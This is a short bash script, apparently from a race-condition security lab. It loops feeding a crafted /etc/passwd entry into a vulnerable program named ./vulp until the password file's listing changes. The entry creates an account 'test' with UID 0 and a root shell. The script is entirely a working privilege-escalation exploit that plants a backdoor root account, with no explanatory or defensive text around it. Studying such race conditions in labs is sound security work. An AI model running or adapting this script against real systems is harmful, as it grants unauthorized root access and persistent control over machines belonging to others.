#!/bin/bash
# target_run.sh

PAYLOAD="test:U6aMy0wojraho:0:0:test:/root:/bin/bash"
CHECK_FILE="ls -l /etc/passwd"
old=$($CHECK_FILE)
new=$($CHECK_FILE)

while [ "$old" == "$new" ]
do
    echo "$PAYLOAD" | ./vulp
    new=$($CHECK_FILE)
done

echo "STOP... The passwd file has been changed"
